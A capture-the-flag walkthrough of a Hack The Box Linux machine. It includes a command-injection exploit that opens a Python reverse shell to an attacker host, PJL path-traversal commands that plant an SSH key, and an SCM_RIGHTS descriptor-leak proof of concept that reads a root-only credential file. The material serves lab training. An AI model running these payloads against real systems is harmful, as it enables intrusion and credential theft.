---
title: "Hack The Box Machine Season 11 - Paperwork - Easy - Linux"
date: 2026-09-09 03:16:04 +0700
categories: [hack-the-box, machine]
tags: [ctf-challenges, htb, lab, season-11]
render_with_liquid: false
---

Difficulty: Easy - Linux

Start scanning 1000 prominent ports with default setting.

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-06c806e947154646b08f3873d601f1ce.png)

```bash
┌──(nhannha㉿conmeo)-[~]
└─$ sudo nmap 10.129.21.196 -A -T4
[sudo] password for nhannha:
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-11 01:07 EDT
Nmap scan report for 10.129.21.196
Host is up (0.45s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Ubuntu 5ubuntu5.4 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.0 (Ubuntu)
|_http-server-header: nginx/1.28.0 (Ubuntu)
|_http-title: Did not follow redirect to http://paperwork.htb/
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 995/tcp)
HOP RTT       ADDRESS
1   454.39 ms 10.10.16.1
2   207.16 ms 10.129.21.196

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 45.17 seconds

┌──(nhannha㉿conmeo)-[~]
└─$
```

Adding the domain to /etc/hosts and access the web.

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-2eccb91afc64f9b652ad0d94455641e0.png)

Check the source code and identified that the server running LPD service at port 1515

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-317df23a4360a6d345df52e8622df189.png)

```python
import socket
import threading
import subprocess
import subprocess

VALID_QUEUE = os.environ.get("LPD_QUEUE")

class LpdHandler(threading.Thread):

    def __init__(self, sock, addr):
        super().__init__()
        self.sock = sock
        self.addr = addr
        self.id = f"[lpd-{addr[1]}]"

    def run(self):
        try:
            data = self.sock.recv(1024)
            if not data: return

            command = data[0]

            if command == 2:
                self.handle_print_job(data)
            elif command in (3, 4):
                self.sock.send(b"Archive_Printer is ready and printing.\n")

        except Exception as e:
            print(f"{self.id} Error: {e}")
        finally:
            self.sock.close()

    def handle_print_job(self, data):
        queue = data[1:].decode().strip()

        if queue not in VALID_QUEUE:
            print(f"{self.id} Rejected: Invalid queue '{queue}'")
            self.sock.send(b'\x01')
            return
        print(f"{self.id} Accepted job for queue: {queue}")
        while True:
            chunk = self.sock.recv(1024)
            if not chunk: break

            subcommand = chunk[0]
            self.sock.send(b'\x00')
                parts = chunk[1:].decode(errors='ignore').split()
                if not parts: continue

                size = int(parts[0])
                content = b""
                while len(content) < size:
                    content += self.sock.recv(size - len(content) + 1)

                decoded_content = content.decode(errors='ignore')

                job_name = "Unknown"
                for line in decoded_content.split('\n'):
                    line = line.strip()
                    if line.startswith('J'):
                        job_name = line[1:]
                        break

                print(f"{self.id} Executing archive for: {job_name}")
                subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)

                self.sock.send(b'\x00')
                self.sock.send(b'\x00')
                while self.sock.recv(4096):
                    pass
                break

class LpdServer:

    def __init__(self, ip='0.0.0.0', port=1515):
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.bind((ip, port))
        self.server.listen(100)
        print(f"[*] LPD Server listening on {port}")

    def run(self):
        while True:
            sock, addr = self.server.accept()
            LpdHandler(sock, addr).start()

if __name__ == "__main__":
    LpdServer(port=1515).run()
```

Using nmap to scan port 1515 to confirm port opened.

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-bd926b847ed62b34b1b34d4209629c5f.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Paperwork]
└─$ sudo nmap 10.129.21.196 -A -T4 -p 1515
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-11 01:17 EDT
Nmap scan report for paperwork.htb (10.129.21.196)
Host is up (0.37s latency).

PORT     STATE SERVICE        VERSION
1515/tcp open  ifor-protocol?
| fingerprint-strings:
|   TerminalServer, TerminalServerCookie:
|_    Archive_Printer is ready and printing.
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port1515-TCP:V=7.95%I=7%D=8/11%Time=6A7AB094%P=x86_64-pc-linux-gnu%r(Te
SF:rminalServerCookie,27,"Archive_Printer\x20is\x20ready\x20and\x20printin
SF:g\.\n")%r(TerminalServer,27,"Archive_Printer\x20is\x20ready\x20and\x20p
SF:rinting\.\n");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops

TRACEROUTE (using port 1515/tcp)
HOP RTT       ADDRESS
1   399.91 ms 10.10.16.1
2   202.95 ms paperwork.htb (10.129.21.196)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
```

Check for server logic, found a command injection vulnerability
Here is the English version.

## OS Command Injection Vulnerability in LPD Server

### 1. Overview

The LPD server processes print jobs submitted by clients over TCP.

While parsing the control file, the server reads the `J` field to obtain the print job name.

```python
job_name = "Unknown"

for line in decoded_content.split('\n'):
    line = line.strip()
    if line.startswith('J'):
        job_name = line[1:]
        break
```

The `job_name` value comes directly from client-controlled input.

The server does not validate, sanitize, or escape this value before using it.

The value is later inserted directly into a shell command:

```python
subprocess.Popen(
    f"echo 'Archive: {job_name}' >> /tmp/archive.log",
    shell=True
)
```

### 2. Vulnerability Type

The vulnerability is classified as:

**OS Command Injection**

The main cause is the use of untrusted input inside a shell command.

The following option is particularly dangerous:

```python
shell=True
```

With `shell=True`, Python passes the generated command string to the operating system shell.

As a result, shell metacharacters contained in `job_name` may be interpreted as part of the command rather than ordinary data.

### 3. Untrusted Data Source

The control file is received directly from the network:

```python
content += self.sock.recv(size - len(content) + 1)
```

The received data is then decoded:

```python
decoded_content = content.decode(errors='ignore')
```

The server extracts the `J` field:

```python
if line.startswith('J'):
    job_name = line[1:]
```

Therefore, the data flow is:

```text
Client
  |
  v
TCP Socket
  |
  v
LPD Control File
  |
  v
J Field
  |
  v
job_name
  |
  v
subprocess.Popen(..., shell=True)
```

There is no validation or sanitization between the network input and the command execution sink.

### 4. Vulnerable Code

The vulnerable section is:

```python
job_name = "Unknown"

for line in decoded_content.split('\n'):
    line = line.strip()

    if line.startswith('J'):
        job_name = line[1:]
        break

subprocess.Popen(
    f"echo 'Archive: {job_name}' >> /tmp/archive.log",
    shell=True
)
```

This follows a typical command injection pattern:

```python
user_input = network_data

subprocess.Popen(
    f"command {user_input}",
    shell=True
)
```

### 5. Impact

An attacker who can control the `J` field may alter the structure of the shell command.

This may result in execution of unintended operating system commands.

Any injected commands would execute with the privileges of the user running the LPD server process.

Therefore, the severity of the vulnerability depends on the privileges assigned to the service account.

### 6. Root Cause

The root cause is not the LPD protocol itself.

The vulnerability is caused by combining attacker-controlled input:

```python
job_name = attacker_controlled_input
```

with direct command-string interpolation:

```python
f"echo 'Archive: {job_name}' ..."
```

and shell execution:

```python
shell=True
```

### 7. Exploit code

```python
#!/usr/bin/env python3
from pwn import *
import time
import base64

HOST = "10.129.18.xx"
PORT = 1515
LHOST = "10.10.17.xx"
LPORT = 4444

def send_stage(r, data, label, wait=0.3):
    r.send(data)
    time.sleep(wait)
    resp = r.recv(numb=1024, timeout=1)
    log.info(f"[{label}] sent {len(data)}B -> resp: {resp}")
    return resp

def main():
    r = remote(HOST, PORT)

    resp1 = send_stage(r, b"\x02\n", "QUEUE_SELECT")
    if resp1 != b"\x00":
        log.failure("Queue không được chấp nhận")
        return

    # python3 reverse shell, dùng single quote bao ngoài -> tránh nested double quote
    py_payload = (
        f"import socket,subprocess,os;"
        f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        f"s.connect(('{LHOST}',{LPORT}));"
        f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
        f"subprocess.call(['/bin/sh','-i'])"
    )
    b64 = base64.b64encode(py_payload.encode()).decode()
    job = f"x'; echo {b64} | base64 -d | python3 - ; echo '"

    content = f"Hkali\nPctf\nJ{job}\nldfA001kali\n".encode()
    header = b"\x02" + f"{len(content)} cfA001kali\n".encode()

    send_stage(r, header, "HEADER")
    send_stage(r, content + b"\x00", "CONTROL_FILE")
    r.close()

if __name__ == "__main__":
    main()
```

Run the exploit to gain reverse shell

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-d5c1691bd26a584e41209d1217cbb375.png)

```bash
┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/Paperwork]
└─$ python3 scriptTEst.py
[+] Opening connection to 10.129.21.196 on port 1515: Done
[*] [QUEUE_SELECT] sent 2B -> resp: b'\x00'
[*] [HEADER] sent 16B -> resp: b'\x00'
[*] [CONTROL_FILE] sent 348B -> resp: b'\x00'
[*] Closed connection to 10.129.21.196 port 1515

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/Paperwork]
└─$

```

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-57aee59de0830d62a272d9cc5e7c7fbc.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Paperwork]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.17.79] from (UNKNOWN) [10.129.21.196] 34056
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=7(lp) gid=7(lp) groups=7(lp)
$
```

Get interactive shell

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-138cdde1db55cad7941fe7b8d5221524.png)

```bash
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
lp@paperwork:/opt/LPDServer$ ^Z
zsh: suspended  nc -lvnp 4444

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Paperwork]
└─$ stty raw -echo; fg
[1]  + continued  nc -lvnp 4444

lp@paperwork:/opt/LPDServer$
lp@paperwork:/opt/LPDServer$ export TERM=xterm-256color
lp@paperwork:/opt/LPDServer$ export SHELL=/bin/zsh
lp@paperwork:/opt/LPDServer$ stty rows 50 columns 104
lp@paperwork:/opt/LPDServer$
```

Checking for valid user and their process, found that archivist /usr/bin/python3 /home/archivist/printer/jetdirect.py 9100

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-a23853aaa84c77a9164a1989c6d0901c.png)

```bash
359 14:40 996 root /usr/bin/vmtoolsd
359 14:40 995 root /usr/bin/VGAuthService
359 14:40 994 root /usr/lib/systemd/systemd-logind
359 14:40 992 root /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
359 14:40 991 lp /usr/bin/python3 /opt/LPDServer/server.py
359 14:40 989 archivist /usr/bin/python3 /home/archivist/printer/jetdirect.py 9100 /home/archivist/printer/ /home/archivist/printer/logs/commands.log
359 14:40 1516 root /sbin/agetty -o -- \u --noreset --noclear - linux
359 14:40 1511 www-data nginx: worker process
359 14:40 1510 www-data nginx: worker process
359 14:40 1509 root nginx: master process /usr/sbin/nginx -g daemon on; master_process on;
359 14:40 1501 root /usr/bin/python3 /usr/bin/paperwork-daemon
359 14:40 1126 _chrony /usr/sbin/chronyd -n -F 1
359 14:40 1079 _chrony /usr/sbin/chronyd -n -F 1
359 14:39 982 root dhclient -1 -4 -v -i -pf /run/dhclient.eth0.pid -lf /var/lib/dhcp/dhclient.eth0.leases -I -df /var/lib/dhcp/dhclient6.eth0.leases eth0
359 14:39 978 messagebus @dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
359 14:39 976 root /usr/sbin/cron -f -P
359 14:39 974 root /usr/bin/python3 /root/staging/CorpoSite/app.py
359 14:39 968 root /bin/sh /usr/lib/systemd/scripts/chronyd-starter.sh -n -F 1
359 14:39 748 _laurel /usr/local/sbin/laurel --config /etc/laurel/config.toml
359 14:39 746 root /usr/sbin/auditd
359 14:39 655 root /usr/lib/systemd/systemd-udevd
359 14:39 645 systemd-resolve /usr/lib/systemd/systemd-resolved
359 14:39 599 root /usr/lib/systemd/systemd-journald
359 14:39 1 root /usr/lib/systemd/systemd --switched-root --system --deserialize=47
```

Connect to service and check for LFI vulnerability. Available to read jetdirect.py.
Confirm LFI

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-f3c072d7f21f823c2d5810c0985cdda6.png)

```bash
lp@paperwork:/opt/LPDServer$ printf '\033%%-12345X@PJL\r\n@PJL FSQUERY NAME="../"\r\n\033%%-12345X' \
> | socat - TCP:127.0.0.1:9100
OK
. TYPE=DIR
.. TYPE=DIR
.cache TYPE=DIR SIZE=4096
.bashrc TYPE=FILE SIZE=3771
.local TYPE=DIR SIZE=4096
.ssh TYPE=DIR SIZE=4096
.profile TYPE=FILE SIZE=807
.lesshst TYPE=FILE SIZE=20
.bash_history TYPE=FILE SIZE=0
user.txt TYPE=FILE SIZE=33
.bash_logout TYPE=FILE SIZE=220
.gnupg TYPE=DIR SIZE=4096
printer TYPE=DIR SIZE=4096
```

Read file jetdirect.py

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-83f92da60aa7342e98fc18c3ca6387e4.png)

```python
lp@paperwork:/opt/LPDServer$ printf '@PJL FSUPLOAD NAME="../../../home/archivist/printer/jetdirect.py" OFFSET=0 SIZE=99999\r\n' \
>   | socat - TCP:127.0.0.1:9100
@PJL FSUPLOAD NAME="../../../home/archivist/printer/jetdirect.py" SIZE=5119
#!/usr/bin/env python3

import os
import sys
import socket
import logging
import re
import hashlib

class PJLServer:
    def __init__(self):
        self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    def listen(self, port=9100, backlog=100):
        self._server.bind(("127.0.0.1", port))
        self._server.listen(backlog)
        logging.info("Listening on port %d" % port)

    def accept(self):
        client, addr = self._server.accept()
        logging.info("[%s] connected" % addr[0])
        return PJLClient(client, addr[0])

class PJLClient:
    def __init__(self, client, address):
        self._client = client
        self._address = address

    def get_line(self):
        """Reads until a newline to get a single PJL command."""
        line = b""
        while True:
            char = self._client.recv(1)
            if not char: return None
            line += char
            if char == b"\n": break
        return line

    def reply(self, message):
        if isinstance(message, str):
            message = message.encode("utf-8")
        self._client.sendall(message)

    def close(self):
        self._client.close()

class Filesystem:
    def __init__(self, root_dir):
        self._root = os.path.abspath(root_dir)

    def _translate(self, path):
        clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
        return os.path.normpath(os.path.join(self._root, clean))

    def listdir(self, name=""):
        target = self._translate(name)
        if not os.path.exists(target): return "FILEERROR=1"
        try:
            items = os.listdir(target)
            res = [". TYPE=DIR", ".. TYPE=DIR"]
            for i in items:
                p = os.path.join(target, i)
                res.append(f"{i} TYPE={'DIR' if os.path.isdir(p) else 'FILE'} SIZE={os.path.getsize(p)}")
            return "\n".join(res)
        except: return "FILEERROR=1"

    def read(self, path):
        target = self._translate(path)
        if os.path.isfile(target):
            with open(target, "rb") as f: return f.read()
        return None

    def write(self, path, data):
        target = self._translate(path)
        try:
            os.makedirs(os.path.dirname(target), exist_ok=True)
            with open(target, "wb") as f: f.write(data)
            return "OK"
        except: return "FILEERROR=1"

fs = None

def handle_download(command, client):
    m = re.search(r'NAME\s*=\s*"([^"]+)"\s*SIZE\s*=\s*(\d+)', command, re.I)
    if not m: return "FILEERROR=1"
    path, size = m.group(1), int(m.group(2))

    logging.info(f"Receiving file: {path} ({size} bytes)")
    data = b""
    while len(data) < size:
        chunk = client._client.recv(min(size - len(data), 4096))
        if not chunk: break
        data += chunk
    return fs.write(path, data)

def handle_upload(command):
    m = re.search(r'NAME\s*=\s*"([^"]+)"', command, re.I)
    if not m: return "FILEERROR=1"
    path = m.group(1)
    data = fs.read(path)
    if data is None: return "FILEERROR=1"
    header = f'@PJL FSUPLOAD NAME="{path}" SIZE={len(data)}\n'.encode("utf-8")
    return header + data

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <PORT> <ROOT_DIR>")
        sys.exit(1)

    fs = Filesystem(sys.argv[2])
    LOG_FILE = "/home/archivist/printer/logs/commands.log"
    logging.basicConfig(
        level=logging.INFO,
        format="%(message)s",
        handlers=[
            logging.FileHandler(LOG_FILE),
            logging.StreamHandler(sys.stdout)
        ]
    )
    server = PJLServer()
    server.listen(int(sys.argv[1]))

    while True:
        client = server.accept()
        while True:
            line_bytes = client.get_line()
            if not line_bytes: break

            # Filter protocol noise
            if b"@" not in line_bytes: continue
            line = line_bytes[line_bytes.find(b"@"):].decode("utf-8", errors="ignore").strip()

            if not line.startswith("@PJL"): continue
            logging.info(f"Command: {line}")

            if "FSDOWNLOAD" in line.upper():
                res = handle_download(line, client)
                client.reply(res + "\r\n")
            elif "FSUPLOAD" in line.upper():
                res = handle_upload(line)
                client.reply(res)
            elif "FSDIRLIST" in line.upper() or "FSQUERY" in line.upper():
                m = re.search(r'NAME\s*=\s*"([^"]+)"', line, re.I)
                res = fs.listdir(m.group(1) if m else "0:/")
                client.reply(res + "\r\n")
            elif "INFO ID" in line.upper():
                client.reply("HP LASERJET 4ML\r\n")
            elif "INFO FILESYS" in line.upper():
                client.reply("VOLUME TOTAL SIZE FREE SPACE LOCATION LABEL STATUS\n0:     1755136    1718272    <HT>     <HT>  READ-WRITE\r\n")
            elif "ECHO" in line.upper():
                client.reply(line + "\r\n")
            else:
                client.reply("OK\r\n")
        client.close()
lp@paperwork:/opt/LPDServer$
```

Create id_rsa.pub

```text
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQC0Emxq....
<SNIP>
```

Write the key to .ssh/authorized_keys.

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-f4512cfcd3eb3ed63c4ad3ecfaede4ef.png)

```bash
lp@paperwork:/opt/LPDServer$ {
> printf '@PJL FSDOWNLOAD NAME="../.ssh/authorized_keys" SIZE=739\r\n'
> printf 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQAB....<SNIP>'
> } | socat - TCP:127.0.0.1:9100
OK
lp@paperwork:/opt/LPDServer$
lp@paperwork:/opt/LPDServer$ printf '@PJL FSUPLOAD NAME="../../../home/archivist/.ssh/authorized_keys" OFFSET=0 SIZE=999999\r\n' \
>   | socat - TCP:127.0.0.1:9100
@PJL FSUPLOAD NAME="../../../home/archivist/.ssh/authorized_keys" SIZE=739
ssh-rsa AAAAB3NzaC1yc2EAAAAD....<SNIP>
lp@paperwork:/opt/LPDServer$
```

Access by SSH and gain the userflag.

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-b635e4ad348bed6d2d9e54fd37a0b233.png)

```bash
┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/Paperwork]
└─$ ssh archivist@10.129.21.196
Last login: Thu May 28 15:22:41 UTC 2026 from 10.10.14.3 on ssh
Welcome to Ubuntu 25.10 (GNU/Linux 6.17.0-40-generic x86_64)

 * Documentation:  https://docs.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro
Last login: Tue Aug 11 06:13:48 2026 from 10.10.17.79
archivist@paperwork:~$ cat user.txt
xxxxxxxxxxx028b39e05bd73cbe9fee
archivist@paperwork:~$
```

Continue to check for privesc to root, using lse.sh, found a suspicious process: /run/paperwork/mgmt.sock

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-1b64e7559751da9493b7716d7dc9c634.png)

```bash
┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/Paperwork]
└─$ cat lse_archivist.txt | grep fst000 -A 100 -n
185:[*] fst000 Writable files outside users home.............................. yes!
186----
187-/run/vmware/guestServicePipe
188-/run/ssh-unix-local/socket
189-/run/dbus/system_bus_socket
190-/run/uuidd/request
191-/run/paperwork/mgmt.sock
192-/run/user/1000
193-/run/user/1000/openssh_agent
194-/run/user/1000/gnupg
195-/run/user/1000/gnupg/S.keyboxd
196-/run/user/1000/gnupg/S.gpg-agent
197-/run/user/1000/gnupg/S.gpg-agent.ssh
198-/run/user/1000/gnupg/S.gpg-agent.extra
199-/run/user/1000/gnupg/S.gpg-agent.browser
200-/run/user/1000/gnupg/S.dirmngr
201-/run/user/1000/bus
202-/run/user/1000/systemd
203-/run/user/1000/systemd/private
204-/run/user/1000/systemd/notify
205-/run/user/1000/systemd/units
206-/run/user/1000/systemd/propagate
207-/run/user/1000/systemd/propagate/.os-release-stage
208-/run/user/1000/systemd/propagate/.os-release-stage/os-release
209-/run/screen
210-/run/lock
211-/run/systemd/io.systemd.Hostname
212-/run/systemd/resolve/io.systemd.Resolve.Monitor
213-/run/systemd/resolve/io.systemd.Resolve
214-/run/systemd/io.systemd.Credentials
215-/run/systemd/journal/stdout
216-/run/systemd/journal/socket
217-/run/systemd/journal/dev-log
218-/run/systemd/io.systemd.ManagedOOM
219-/run/systemd/userdb/io.systemd.DynamicUser
220-/run/systemd/notify
221-/var/crash
222-/var/tmp
223-/tmp
224-/tmp/tmp.sbzFS97w6s
225-/tmp/tmp.j2Cxh0cTTX
226-/tmp/lse_archivist.txt
227-/tmp/lse.sh
228-/tmp/.font-unix
229-/tmp/.XIM-unix
230-/tmp/.ICE-unix
231-/tmp/.X11-unix
232-/usr/bin/bash
233-/run/user/1000/systemd/units/invocation:ssh-agent.socket
234-/run/user/1000/systemd/units/invocation:gpg-agent.socket
235-/run/user/1000/systemd/units/invocation:gpg-agent-ssh.socket
236-/run/user/1000/systemd/units/invocation:dbus.socket
237----
```

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-a870000d3cee4ec60b7ecbc22b5427b4.png)

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-0969f05e4fa7e5b7f7c752bd0f0290c1.png)

```bash
1758-[*] pro020 Processes running with root permissions......................... yes!
1759----
1760-START      PID     USER COMMAND
1761-14:40      996     root /usr/bin/vmtoolsd
1762-14:40      995     root /usr/bin/VGAuthService
1763-14:40      994     root /usr/lib/systemd/systemd-logind
1764-14:40      992     root /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
1765-14:40     1516     root /sbin/agetty -o -- \u --noreset --noclear - linux
1766-14:40     1509     root nginx: master process /usr/sbin/nginx -g daemon on; master_process on;
1767:14:40     1501     root /usr/bin/python3 /usr/bin/paperwork-daemon
1768-14:39      982     root dhclient -1 -4 -v -i -pf /run/dhclient.eth0.pid -lf /var/lib/dhcp/dhclient.eth0.leases -I -df /var/lib/dhcp/dhclient6.eth0.leases eth0
1769-14:39      976     root /usr/sbin/cron -f -P
1770-14:39      974     root /usr/bin/python3 /root/staging/CorpoSite/app.py
1771-14:39      968     root /bin/sh /usr/lib/systemd/scripts/chronyd-starter.sh -n -F 1
1772-14:39      746     root /usr/sbin/auditd
1773-14:39      655     root /usr/lib/systemd/systemd-udevd
1774-14:39      599     root /usr/lib/systemd/systemd-journald
1775-14:39        1     root /usr/lib/systemd/systemd --switched-root --system --deserialize=47
```

Check source of daemon

```python
archivist@paperwork:~$ file /usr/bin/paperwork-daemon
/usr/bin/paperwork-daemon: Python script, ASCII text executable
archivist@paperwork:~$ cat /usr/bin/paperwork-daemon
#!/usr/bin/python3
import socket, os, array, hashlib
import zipfile
import shutil

try:
    admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)
except Exception:
    os._exit(1)

LOG_PATH = "/home/archivist/printer/logs/commands.log"

def get_admin_secret():
    data = os.pread(admin_fd, 1024, 0).decode().strip()
    if "ADMIN_PASSWORD=" in data:
        return data.split("ADMIN_PASSWORD=")[1].split("\n")[0]
    return data

def scan_for_malice():
    if not os.path.exists(LOG_PATH):
        return False
    with open(LOG_PATH, 'r') as f:
        content = f.read().upper()
        if any(trigger in content for trigger in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"]):
            return True
    return False

def trigger_lockdown(conn):
    try:
        log_fd = os.open(LOG_PATH, os.O_RDONLY)
        evidence_bundle = array.array("i", [log_fd, admin_fd])
        msg = b"ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED."
        conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])

        zip_path = "/root/quarantine/evidence.zip"
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            zipf.write(LOG_PATH, arcname="commands.log")


        with open(LOG_PATH, 'w') as f:
            f.truncate(0)

        os.close(log_fd)
    except:
        pass

def main():
    socket_path = "/run/paperwork/mgmt.sock"
    if os.path.exists(socket_path): os.remove(socket_path)
    if not os.path.exists("/run/paperwork"): os.makedirs("/run/paperwork")

    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.bind(socket_path)
    os.chmod(socket_path, 0o660)
    os.chown(socket_path, 0, 1000)
    s.listen(5)

    while True:
        conn, _ = s.accept()

        if scan_for_malice():
            trigger_lockdown(conn)
        else:
            secret = get_admin_secret()
            token = hashlib.sha256(f"SYSTEM_CLEAN:{secret}".encode()).hexdigest()
            conn.sendall(f"STATUS: SYSTEM_CLEAN\nSIGNATURE: {token}\n".encode())

        conn.close()

if __name__ == "__main__":
    main()
archivist@paperwork:~$
```

## Privilege Escalation Report — `paperwork-daemon` Unix Socket FD Leak (archivist → root)

**Target:** paperwork.htb (HTB Season 11) **Component:** `/usr/bin/paperwork-daemon` (root, systemd `paperwork.service`) **Vector:** Unix domain socket `/run/paperwork/mgmt.sock` **Class:** CWE-403 (Exposure of File Descriptor to Unintended Control Sphere) via `SCM_RIGHTS` **Severity:** Critical (archivist → root file read)

### Summary

`paperwork-daemon` runs as root and keeps an open file descriptor to a root-only credential file, `/etc/paperwork/admin_pins.conf`, for its entire lifetime. On each connection to its management socket, the daemon checks a log file that is owned and writable by the low-privileged user `archivist` for "malicious" trigger words. If found, it enters an "incident lockdown" routine that passes ancillary data (`SCM_RIGHTS`) containing **both** the log fd and the admin-secret fd to the connecting client.

Because Unix permission checks happen at `open()` time and not at fd-duplication time, any process receiving the passed fd can read the root-only file directly — bypassing filesystem permissions entirely.

### Root Cause

```python
admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)  # opened once, as root, kept alive

def scan_for_malice():
    # reads a file OWNED BY archivist (world-writable by them)
    with open(LOG_PATH, 'r') as f:
        content = f.read().upper()
    return any(t in content for t in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"])

def trigger_lockdown(conn):
    log_fd = os.open(LOG_PATH, os.O_RDONLY)
    evidence_bundle = array.array("i", [log_fd, admin_fd])
    conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])
    ...
```

`socket.bind()` on `mgmt.sock` is `chmod 660`, `chown root:archivist` — connectable by `archivist` by design (legitimate status-check use case). The trigger condition (`scan_for_malice`) is keyed off content the same low-privileged user fully controls, letting them self-trigger the lockdown path and receive the leaked `admin_fd`.

### Attack Chain

1. Write a trigger string into the attacker-owned log file consumed by `scan_for_malice()`.
2. Connect to `mgmt.sock`.
3. Receive ancillary data via `recvmsg()` with `SCM_RIGHTS` — daemon hands over a duplicate of `admin_fd`.
4. `pread()` the fd directly to dump `/etc/paperwork/admin_pins.conf` as root would see it, with no read permission required on the path itself.

### PoC

```python
#!/usr/bin/env python3
import socket, array, os

SOCK_PATH = "/run/paperwork/mgmt.sock"
LOG_PATH  = "/home/archivist/printer/logs/commands.log"

# 1. Self-trigger the "malice" detector on attacker-owned log
with open(LOG_PATH, "w") as f:
    f.write("FSQUERY\n")

# 2. Connect and receive SCM_RIGHTS ancillary data
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK_PATH)

fds = array.array("i")
fd_size = fds.itemsize
msg, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_LEN(2 * fd_size))

for cmsg_level, cmsg_type, cmsg_data in ancdata:
    if cmsg_level == socket.SOL_SOCKET and cmsg_type == socket.SCM_RIGHTS:
        fds.frombytes(cmsg_data[:2 * fd_size])

log_fd, admin_fd = fds
print("[*] server msg:", msg)
print("[*] leaked fds:", list(fds))

# 3. Read the root-only file through the leaked fd
data = os.pread(admin_fd, 4096, 0)
print("[+] /etc/paperwork/admin_pins.conf ->\n", data.decode())

os.close(log_fd)
os.close(admin_fd)
s.close()
```

**Run:**

```bash
python3 poc_scm_rights.py
```

### Impact

Arbitrary read of `/etc/paperwork/admin_pins.conf` as root, with no prior filesystem read access to the path. Recovered credentials/PINs are usable against downstream root-owned services (`corposite.service`, admin interfaces bound to `127.0.0.1:1337`, etc.), enabling full privilege escalation.

### Remediation

